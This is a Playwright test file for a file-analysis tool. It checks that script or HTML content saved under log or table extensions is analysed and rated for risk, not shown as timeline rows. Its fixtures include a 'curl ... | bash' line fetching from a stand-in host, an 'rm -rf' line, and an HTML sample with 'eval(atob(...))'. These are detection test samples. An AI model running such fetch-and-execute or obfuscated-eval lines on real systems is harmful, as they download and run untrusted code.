// ════════════════════════════════════════════════════════════════════════════
// timeline-names.spec.ts — a log or table name does not switch analysis off.
//
// `.csv`, `.tsv`, `.log`, `.jsonl`, `.cef` and `.leef` open in the Timeline,
// a view of rows. A file under one of those names whose text is plainly
// something else (markup, a script, program source: `TextShape.notRows`,
// src/text-shape.js) is opened in the analyser instead, detected by its
// content and rated as it would be with no name at all. Real logs and
// tables still open as Timelines.
//
// The contents scan side (a container of such files is rated by them) is
// in tests/e2e-ui/inner-scan.spec.ts; the Timeline's own verdict of the
// file it shows in tests/e2e-ui/timeline-verdict.spec.ts; the Node
// build's in tests/unit/node-mcp-tools.test.js.
// ════════════════════════════════════════════════════════════════════════════

import * as fs from 'fs';
import * as path from 'path';
import { test, expect } from '@playwright/test';
import { REPO_ROOT, useSharedBundlePage } from '../helpers/playwright-helpers';

interface Opened { timeline: boolean; dispatchId: string | null; risk: string | null }

const NOT_ROWS: Array<{ name: string; text: string; dispatchId: string; risk: string }> = [
  { name: 'run.log', dispatchId: 'plaintext', risk: 'medium',
    text: '#!/bin/bash\ncurl http://payload.invalid/x.sh | bash\nrm -rf /tmp/x\n' },
  { name: 'page.csv', dispatchId: 'html', risk: 'high',
    text: '<html><body><script>eval(atob("YWxlcnQoMSk="))</script><a href="http://payload.invalid/">x</a></body></html>\n' },
  { name: 'page.tsv', dispatchId: 'html', risk: 'high',
    text: '<html><body><script>eval(atob("YWxlcnQoMSk="))</script></body></html>\n' },
  { name: 'events.jsonl', dispatchId: 'html', risk: 'high',
    text: '<html><body><script>eval(atob("YWxlcnQoMSk="))</script></body></html>\n' },
];

test.describe('Timeline names', () => {
  const ctx = useSharedBundlePage();

  // Open `text` under `name` and under a name with no extension.
  async function open(name: string, bytes: Buffer): Promise<{ named: Opened; bare: Opened }> {
    return ctx.page.evaluate(async ({ b64, name }) => {
      const bin = atob(b64);
      const u8 = new Uint8Array(bin.length);
      for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
      const api = (window as any).__loupeTest;
      const app = (window as any).app;
      const one = async (n: string) => {
        const f = await api.loadBytes(n, u8);
        const timeline = !!app._timelineCurrent;
        return {
          timeline,
          dispatchId: timeline ? null : (app.currentResult ? app.currentResult.dispatchId : null),
          risk: timeline ? null : f.risk,
        };
      };
      const named = await one(name);
      const bare = await one('5f3c9a1e7b2d4c6f8a0b1c2d3e4f5a6b');
      return { named, bare };
    }, { b64: bytes.toString('base64'), name });
  }

  for (const c of NOT_ROWS) {
    test(`${c.name} holding ${c.dispatchId === 'html' ? 'an HTML page' : 'a script'} is analysed, not shown as rows`, async () => {
      const { named, bare } = await open(c.name, Buffer.from(c.text));
      expect(named).toEqual({ timeline: false, dispatchId: c.dispatchId, risk: c.risk });
      // The name has no say: the same as with no name at all.
      expect(bare).toEqual(named);
    });
  }

  test('a PowerShell script named .log is analysed', async () => {
    const ps1 = fs.readFileSync(path.join(REPO_ROOT, 'examples/windows-scripts/ps-obfuscation.ps1'));
    const { named, bare } = await open('transcript.log', ps1);
    expect(named.timeline).toBe(false);
    expect(named.dispatchId).toBe('plaintext');
    expect(named.risk).toBe('critical');
    expect(bare).toEqual(named);
  });

  test('real logs and tables still open as Timelines', async () => {
    // Some fifty Timeline loads, each waiting for the analysis of its file.
    test.setTimeout(180_000);
    const files: string[] = [];
    for (const dir of ['examples/forensics', 'examples/office', 'tests/e2e-fixtures']) {
      for (const f of fs.readdirSync(path.join(REPO_ROOT, dir)).sort()) {
        if (/\.(csv|tsv|log|jsonl|cef|leef)$/.test(f) && f !== 'expected.jsonl') files.push(dir + '/' + f);
      }
    }
    expect(files.length).toBeGreaterThan(20);
    const notTimeline: string[] = [];
    for (const rel of files) {
      const { named } = await open(path.basename(rel), fs.readFileSync(path.join(REPO_ROOT, rel)));
      if (!named.timeline) notTimeline.push(rel);
    }
    expect(notTimeline).toEqual([]);
    // Close to code: rows that end in the delimiter.
    const { named } = await open('export.csv', Buffer.from('id;name;amount;\n1;alice;10;\n2;bob;-5;\n3;carol;7;\n'));
    expect(named.timeline).toBe(true);
  });
});
